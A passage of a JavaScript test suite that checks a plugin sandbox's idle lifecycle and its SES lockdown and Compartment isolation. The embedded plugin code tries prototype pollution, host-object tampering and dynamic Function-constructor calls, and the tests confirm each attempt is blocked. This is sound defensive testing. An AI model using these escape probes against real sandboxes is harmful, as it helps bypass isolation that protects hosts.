        hasMethod: (name) => name === 'slow' || name === 'quick',
        call: (method) => {
          if (method === 'slow') {
            return new Promise((resolve) => {
              releaseSlowCall = () => resolve('done');
            });
          }
          if (failNextWithTimeout) {
            failNextWithTimeout = false;
            return Promise.reject(new Error('timeout'));
          }
          return Promise.resolve('ok');
        },
        dispose: () => { disposedCount += 1; },
      };
    },
  });

  runtime.subscribe(() => { stateChanges += 1; });
  await runtime.refresh();

  // Initial metrics before first boot
  assert.deepEqual(runtime.getRuntimeMetrics('plip.idle'), {
    health: 'idle',
    activeCalls: 0,
    bootCount: 0,
    lastActivityAt: null,
    consecutiveFailures: 0,
    exportedMethodCount: 0,
    isolation: null,
  });

  // Start a slow call lasting longer than idleTimeoutMs: busy worker must NOT be reclaimed.
  const slowPromise = runtime.callPlugin('plip.idle', 'slow');
  for (let i = 0; i < 20 && !releaseSlowCall; i += 1) {
    await new Promise((resolve) => setTimeout(resolve, 5));
  }
  const activeMetrics = runtime.getRuntimeMetrics('plip.idle');
  assert.equal(activeMetrics.health, 'ready');
  assert.equal(activeMetrics.activeCalls, 1);
  assert.equal(activeMetrics.bootCount, 1);
  assert.equal(activeMetrics.exportedMethodCount, 2);
  assert.equal(typeof activeMetrics.lastActivityAt, 'number');

  // Wait past idleTimeoutMs while call is still active
  await new Promise((resolve) => setTimeout(resolve, 70));
  assert.equal(disposedCount, 0);
  assert.equal(runtime.getHealth('plip.idle'), 'ready');

  // Complete slow call
  releaseSlowCall();
  assert.equal(await slowPromise, 'done');
  assert.equal(runtime.getRuntimeMetrics('plip.idle').activeCalls, 0);

  // Record a single timeout failure (below maxFailures=3) so we can verify idle reclamation preserves failure count
  failNextWithTimeout = true;
  await assert.rejects(() => runtime.callPlugin('plip.idle', 'quick'), /timeout/);
  assert.equal(runtime.getRuntimeMetrics('plip.idle').consecutiveFailures, 1);
  assert.equal(runtime.getHealth('plip.idle'), 'ready');

  const changesBeforeIdle = stateChanges;
  // Wait for idle timeout to reclaim the idle sandbox
  await new Promise((resolve) => setTimeout(resolve, 80));
  assert.equal(disposedCount, 1);
  assert.ok(stateChanges > changesBeforeIdle, 'idle disposal should emit a state change');

  const idleMetrics = runtime.getRuntimeMetrics('plip.idle');
  assert.equal(idleMetrics.health, 'idle');
  assert.equal(idleMetrics.activeCalls, 0);
  assert.equal(idleMetrics.bootCount, 1);
  assert.equal(idleMetrics.consecutiveFailures, 1);
  assert.equal(idleMetrics.exportedMethodCount, 0);
  assert.equal(typeof idleMetrics.lastActivityAt, 'number');

  const lifecycleLogs = diagnostics.getEntries('plip.idle', { category: 'lifecycle' });
  assert.ok(
    lifecycleLogs.some((entry) => entry.message === 'Sandbox disposed (idle)'),
    'should record lifecycle diagnostic for idle disposal',
  );

  // Subsequent call reboots cleanly and increments bootCount
  assert.equal(await runtime.callPlugin('plip.idle', 'quick'), 'ok');
  assert.equal(bootCount, 2);
  const rebootMetrics = runtime.getRuntimeMetrics('plip.idle');
  assert.equal(rebootMetrics.health, 'ready');
  assert.equal(rebootMetrics.bootCount, 2);
  assert.equal(rebootMetrics.consecutiveFailures, 0);
  assert.equal(rebootMetrics.exportedMethodCount, 2);

  // Calling invalidate clears any pending idle timer so no extra idle disposal occurs later
  const idleCountBeforeInvalidate = diagnostics
    .getEntries('plip.idle', { category: 'lifecycle' })
    .filter((e) => e.message === 'Sandbox disposed (idle)').length;
  runtime.invalidate('plip.idle');
  assert.equal(disposedCount, 2);
  await new Promise((resolve) => setTimeout(resolve, 70));
  assert.equal(disposedCount, 2);
  const idleCountAfterInvalidate = diagnostics
    .getEntries('plip.idle', { category: 'lifecycle' })
    .filter((e) => e.message === 'Sandbox disposed (idle)').length;
  assert.equal(idleCountAfterInvalidate, idleCountBeforeInvalidate);

  runtime.disposeAll();
});

test('SES sandbox: lockdown + Compartment isolation, frozen primordials, hardened host, and zero ambient globals', async () => {
  const calls = [];
  const rpc = makeRpc(calls);

  const entryCode = `
    module.exports = {
      probeIsolation() {
        const tryMutate = (fn) => {
          try {
            fn();
            return 'mutated';
          } catch (err) {
            return err && err.name ? err.name : 'threw';
          }
        };

        return {
          // 1. Prototype pollution attempts must throw TypeError
          objectProtoPollute: tryMutate(() => { Object.prototype.polluted = 1; }),
          arrayProtoPush: tryMutate(() => { Array.prototype.push = () => 99; }),
          mapProtoGet: tryMutate(() => { Map.prototype.get = () => 'x'; }),
          promiseProtoThen: tryMutate(() => { Promise.prototype.then = () => {}; }),
          // Verify intrinsics remain genuinely intact after attempted pollution
          intrinsicsIntact: (
            !('polluted' in {})
            && [1, 2].push(3) === 3
            && new Map([['k', 'v']]).get('k') === 'v'
            && typeof Promise.prototype.then === 'function'
          ),

          // 2. Host endowment must be deeply harden()-frozen
          hostFrozen: Object.isFrozen(host) && Object.isFrozen(host.http) && Object.isFrozen(host.storage),
          hostHttpFetchMutate: tryMutate(() => { host.http.fetch = () => {}; }),
          hostInjectProp: tryMutate(() => { host.injected = 1; }),
          hostStorageMutate: tryMutate(() => { host.storage.get = () => 'pwn'; }),

          // 3. Un-endowed ambient globals must be undefined inside Compartment
          fetch: typeof fetch,
          postMessage: typeof postMessage,
          addEventListener: typeof addEventListener,
          XMLHttpRequest: typeof XMLHttpRequest,
          WebSocket: typeof WebSocket,
          EventSource: typeof EventSource,
          Worker: typeof Worker,
          indexedDB: typeof indexedDB,
          caches: typeof caches,
          navigator: typeof navigator,
          importScripts: typeof importScripts,
          self: typeof self,
          window: typeof window,

          // 4. Dynamic code construction & SES control handles blocked inside Compartment
          evalType: typeof eval,
          functionType: typeof Function,
          compartmentType: typeof Compartment,
          lockdownType: typeof lockdown,
          fnCtorCall: tryMutate(() => { (function () {}).constructor('return 1')(); }),
          asyncFnCtorCall: tryMutate(() => { (async function () {}).constructor('return 1')(); }),
          genFnCtorCall: tryMutate(() => { (function* () {}).constructor('return 1')(); }),
          urlCreateObjectURL: typeof URL.createObjectURL,
        };
      },
    };
  `;

  const sandbox = await createPluginSandbox(entryCode, rpc, {
    defaultTimeoutMs: 2_000,
    createWorker: createVmWorkerFactory(),
    sesLockdownSource: REAL_SES_LOCKDOWN_SOURCE,
  });

  assert.deepEqual(sandbox.isolation, {
    sesLockedDown: true,
    compartmentIsolated: true,
  });
  assert.equal(Object.isFrozen(sandbox.isolation), true);

  const report = await sandbox.call('probeIsolation');
  assert.deepEqual(report, {
    objectProtoPollute: 'TypeError',
    arrayProtoPush: 'TypeError',
    mapProtoGet: 'TypeError',
    promiseProtoThen: 'TypeError',
    intrinsicsIntact: true,
    hostFrozen: true,
    hostHttpFetchMutate: 'TypeError',
    hostInjectProp: 'TypeError',
    hostStorageMutate: 'TypeError',
    fetch: 'undefined',
    postMessage: 'undefined',
    addEventListener: 'undefined',
    XMLHttpRequest: 'undefined',
    WebSocket: 'undefined',
    EventSource: 'undefined',
    Worker: 'undefined',
    indexedDB: 'undefined',
    caches: 'undefined',
    navigator: 'undefined',
    importScripts: 'undefined',
    self: 'undefined',
    window: 'undefined',
    evalType: 'undefined',
    functionType: 'undefined',
    compartmentType: 'undefined',
    lockdownType: 'undefined',
    fnCtorCall: 'TypeError',
    asyncFnCtorCall: 'TypeError',
    genFnCtorCall: 'TypeError',
    urlCreateObjectURL: 'undefined',
  });

  sandbox.dispose();

  // Host Node realm must NEVER be locked down or mutated by Worker SES lockdown.
  assert.equal(Object.isFrozen(Object.prototype), false);
  assert.equal(Object.isFrozen(Array.prototype), false);
  assert.equal(Object.isFrozen(URL.prototype), false);
  assert.equal(Object.isFrozen(TextEncoder.prototype), false);
});

test('SES sandbox: async source-plugin workflow with host RPC, URL, TextEncoder, timers, JSON, Map, and RegExp', async () => {
  const calls = [];
  const store = new Map();
  const rpc = makeRpc(calls, {
    http: {
      fetch: async (req) => {
        calls.push(['http.fetch', req.url]);
        return {
          status: 200,
          url: req.url,
          headers: { 'content-type': 'application/json' },
          bodyText: JSON.stringify({ items: [{ id: 'book-42', title: 'Hardened JS Guide' }] }),
        };
      },
    },
    storage: {
      get: async (key) => {
        calls.push(['storage.get', key]);
        return store.get(key) ?? null;
      },
      set: async (key, value) => {
        calls.push(['storage.set', key, value]);
        store.set(key, value);
      },
      remove: async (key) => {
        calls.push(['storage.remove', key]);
        store.delete(key);
      },
    },
  });

  const entryCode = `
    module.exports = {
      async search({ query }) {
        console.log('searching', query);
        const params = new URLSearchParams({ q: query, page: '1' });
        const endpoint = new URL('/api/search?' + params.toString(), 'https://catalog.example.org');
        const res = await host.http.fetch({ url: endpoint.toString() });
        const parsed = JSON.parse(res.bodyText);
        const byId = new Map(parsed.items.map((item) => [item.id, item]));
        const matched = /^book-(\\d+)$/.exec(parsed.items[0].id);

        await host.storage.set('lastQuery', query);
        const storedQuery = await host.storage.get('lastQuery');

        const encoded = Array.from(new TextEncoder().encode(query));
        const decoded = new TextDecoder().decode(new Uint8Array(encoded));

        const timerResult = await new Promise((resolve) => {
          const handle = setTimeout(() => resolve('timer-ok'), 5);
          if (handle === undefined) resolve('missing-handle');
        });

        let stringTimerError = null;
        try {
          setTimeout('1 + 1', 1);
        } catch (err) {
          stringTimerError = err && err.message ? err.message : String(err);
        }

        let stringIntervalError = null;
        try {
          setInterval('1 + 1', 1);
        } catch (err) {
          stringIntervalError = err && err.message ? err.message : String(err);
        }

        return {
          endpoint: endpoint.toString(),
          firstTitle: byId.get('book-42').title,
          numericId: matched ? matched[1] : null,
          storedQuery,
          encoded,
          decoded,
          timerResult,
          stringTimerError,
          stringIntervalError,
        };
      },
    };
  `;

  const sandbox = await createPluginSandbox(entryCode, rpc, {
    defaultTimeoutMs: 2_000,
    createWorker: createVmWorkerFactory(),
    sesLockdownSource: REAL_SES_LOCKDOWN_SOURCE,
  });

  assert.deepEqual(sandbox.isolation, {
    sesLockedDown: true,
    compartmentIsolated: true,
  });

  const result = await sandbox.call('search', { query: 'ses' });
  assert.deepEqual(result, {
    endpoint: 'https://catalog.example.org/api/search?q=ses&page=1',
    firstTitle: 'Hardened JS Guide',
    numericId: '42',
    storedQuery: 'ses',
    encoded: [115, 101, 115],
    decoded: 'ses',
    timerResult: 'timer-ok',
    stringTimerError: 'string_timer_blocked',
    stringIntervalError: 'string_timer_blocked',
  });

  assert.ok(
    calls.some(([method, arg]) => method === 'log.info' && arg === 'searching ses'),
    'compartment console.log should forward safely to host.log.info',
  );
  sandbox.dispose();
});

test('SES sandbox: rejects syntax errors cleanly and falls back to embedded factory under strict CSP', async () => {
  // Real SyntaxError must fail initialization even when SES is active.
  await assert.rejects(
    () =>
      createPluginSandbox('function broken( {', makeRpc([]), {
        defaultTimeoutMs: 2_000,
        createWorker: createVmWorkerFactory(),
        sesLockdownSource: REAL_SES_LOCKDOWN_SOURCE,
      }),
    /Unexpected|Syntax/i,
  );

  // Under strict CSP (codeGeneration.strings === false), lockdown() still freezes
  // primordials & hardens `host`, while EvalError on Compartment.evaluate cleanly
  // falls back to the statically parsed embedded factory.
  const entryCode = `
    module.exports = {
      check() {
        let protoBlocked = false;
        try { Object.prototype.polluted = 1; } catch (e) { protoBlocked = e instanceof TypeError; }
        let hostBlocked = false;
        try { host.http.fetch = () => {}; } catch (e) { hostBlocked = e instanceof TypeError; }
        return {
          protoBlocked,
          hostBlocked,
          fetchType: typeof fetch,
          evalType: typeof eval,
          compartmentType: typeof Compartment,
        };
      },
    };
  `;
  const cspSandbox = await createPluginSandbox(entryCode, makeRpc([]), {
    defaultTimeoutMs: 2_000,
    createWorker: createVmWorkerFactory({
      embeddedEntryCode: entryCode,
      contextOptions: { codeGeneration: { strings: false } },
    }),
    sesLockdownSource: REAL_SES_LOCKDOWN_SOURCE,
  });

  assert.deepEqual(cspSandbox.isolation, {
    sesLockedDown: true,
    compartmentIsolated: false,
  });
  assert.deepEqual(await cspSandbox.call('check'), {
    protoBlocked: true,
    hostBlocked: true,
    fetchType: 'undefined',
    evalType: 'undefined',
    compartmentType: 'undefined',
  });
  cspSandbox.dispose();
});

test('SES sandbox: explicit sesLockdownSource: null falls back cleanly to Worker-level hardening', async () => {
  const calls = [];
  const sandbox = await createPluginSandbox(
    `
      module.exports = {
        probe() {
          const proto = Object.getPrototypeOf(self);
          return {
            fetch: typeof self.fetch,
            protoFetch: typeof (proto && proto.fetch),
            postMessage: typeof self.postMessage,
            evalType: typeof self.eval,
            functionType: typeof self.Function,
            hostFrozen: Object.isFrozen(host),
          };
        },
        async fetchOk() {
          const res = await host.http.fetch({ url: 'https://example.com/fallback' });
          return res.status;
        },
      };
    `,
    makeRpc(calls),
    {
      defaultTimeoutMs: 500,
      createWorker: createVmWorkerFactory(),
      sesLockdownSource: null,
    },
  );

  assert.deepEqual(sandbox.isolation, {
    sesLockedDown: false,
    compartmentIsolated: false,
  });
  assert.deepEqual(await sandbox.call('probe'), {
    fetch: 'undefined',
    protoFetch: 'undefined',
    postMessage: 'undefined',
    evalType: 'undefined',
    functionType: 'undefined',
    hostFrozen: true,
  });
  assert.equal(await sandbox.call('fetchOk'), 200);
  sandbox.dispose();
});
